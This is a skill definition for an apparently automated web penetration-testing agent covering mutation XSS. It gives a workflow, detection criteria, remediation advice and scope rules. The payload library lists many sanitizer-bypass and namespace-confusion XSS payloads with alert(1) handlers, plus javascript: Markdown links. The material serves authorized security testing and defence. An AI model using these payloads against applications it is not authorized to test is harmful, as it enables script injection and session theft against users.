---
skill: mutation-xss
name: Mutation XSS (mXSS) Testing
version: 1.0.0
category: xss
severity: high
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, mxss, dom, parser, sanitizer-bypass]
inputs: [target, endpoints, parameter, sanitizer, render_context]
outputs: [findings.json, poc/, evidence/]
---

# Mutation XSS (mXSS)

## Purpose
Detect XSS that arises when a sanitizer serialises and re-parses HTML,
causing the DOM to mutate into executable markup — bypassing filters that
look safe on first parse (DOMPurify, Sanitizer API, custom regex sanitisers,
innerHTML round-trips).

## When to Use
- Application uses `innerHTML`, `outerHTML`, `insertAdjacentHTML`,
  `document.write`, or `jQuery.html` with a sanitiser.
- DOMPurify / Sanitizer API / custom sanitizer is in use.
- Content is stored, then re-serialised and re-rendered.
- "Safe HTML" / rich-text / Markdown renderers.
- Any case where sanitised HTML is re-parsed by a different parser
  (HTML → XML → HTML, or HTML5 parser vs XML parser).

## Preconditions & Signals
- Client-side sanitiser is present (DOMPurify, Sanitizer API, `xss` npm).
- Server-side sanitizer (bleach, html-sanitizer, AntiSamy).
- HTML is serialised to string and re-parsed (SSR → CSR hydration, WYSIWYG
  editors, template round-trips).
- Parser mismatch (e.g. HTML5 vs XHTML parser).

## Agent Workflow
1. **Identify sanitiser** — inspect JS for DOMPurify, Sanitizer API,
   `xss`, `sanitize-html`, `bleach`, AntiSamy, custom regex.
2. **Identify re-parse flow** — find where sanitised HTML is serialised
   and re-parsed (innerHTML round-trip, hydration, template rendering).
3. **Baseline** — confirm sanitizer blocks standard payloads.
4. **Parser-mismatch probes** — inject markup that parses differently in
   HTML5 vs XML, or in one namespace vs another.
5. **Namespace confusion** — `<svg>`, `<math>`, `<template>` nested tricks.
6. **Mutation probes** — use payloads that are safe on first parse but
   mutate to executable on re-parse.
7. **Confirm execution** — headless browser with DOM instrumentation;
   detect via `window.__xss` or OOB.
8. **Evidence** — original payload, first-parse DOM, re-parsed DOM,
   execution evidence.

## Payload Library

**Classic DOMPurify bypasses (versions < 2.x)**
```html
<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">
<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">
<svg><p><style><g title="</style><img src=x onerror=alert(1)>">
```

**Namespace confusion**
```html
<svg><p><style><a id="</style><img src=1 onerror=alert(1)>">
<math><mtext><style><img src=1 onerror=alert(1)></style></mtext></math>
<svg><title><style><img src=1 onerror=alert(1)></style></title></svg>
```

**Template / shadow DOM tricks**
```html
<template><svg><style><img src=1 onerror=alert(1)></style></svg></template>
<template><script>alert(1)</script></template>
```

**Form / comment mutation**
```html
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>
```

**HTML5 parser vs XML parser mismatch**
```html
<?xml version="1.0"?>
<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>
```

**CDATA mutation**
```html
<![CDATA[<img src=1 onerror=alert(1)>]]>
```

**Foreign content / integration points**
```html
<svg><foreignObject><img src=1 onerror=alert(1)></foreignObject></svg>
```

**HTML entities that decode on re-parse**
```html
&lt;img src=1 onerror=alert(1)&gt;
```

**Comment-based mutation**
```html
<!--><img src=1 onerror=alert(1)>-->
<!--<img src=1 onerror=alert(1)>-->
```

**Style-based mutation**
```html
<style><img src=1 onerror=alert(1)></style>
```

**Known DOMPurify mXSS (CVE-2024-45801 style)**
```html
<div><style></style><img src=x onerror=alert(1)></div>
```

**TextArea / Title mutation**
```html
<textarea><img src=1 onerror=alert(1)></textarea>
<title><img src=1 onerror=alert(1)></title>
```

**Markdown → HTML mutation**
```
![x](x" onerror="alert(1))
[x](javascript:alert(1))
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Payload survives sanitiser and executes | mXSS confirmed |
| First-parse DOM safe, re-parsed DOM executable | mXSS confirmed |
| `window.__xss` set after re-parse | Confirmed |
| OOB callback from re-parsed context | Confirmed |
| Payload encoded/removed after sanitisation | Not mXSS |

## False Positives
- Payload blocked by sanitiser on both parses.
- Sanitiser version is patched.
- CSP blocks inline execution.
- Browser version doesn't exhibit the parser quirk.

## Tooling
`Playwright`/`Puppeteer` (DOM diffing), `DOMPurify` test harness,
`mXSS` test corpora (Cure53, research repos), `Burp Suite` (Repeater),
`interactsh-client`, `sanitizer-bypass` research lists.

## Reporting
Endpoint, parameter, sanitiser/version, payload, first-parse vs re-parse
DOM diff, execution evidence, impact (XSS in rich-text/admin contexts),
CVSS.

## Remediation
- Upgrade DOMPurify / sanitiser to latest.
- Use Trusted Types and `require-trusted-types-for 'script'`.
- CSP with `script-src 'self'` and nonces.
- Avoid HTML serialisation round-trips; render via safe APIs.
- Server-side sanitisation as defence-in-depth.
- Use the browser Sanitizer API where available.

## Safety & Rules
- Authorized scope only.
- Use `alert(document.domain)` or OOB canary.
- Do not exfiltrate real cookies.
- Test in a clean browser profile; clear storage after.
- Log every payload and DOM diff.

## References
- Cure53: "mXSS research"
- OWASP: "Mutation XSS"
- CWE-79
- DOMPurify security advisories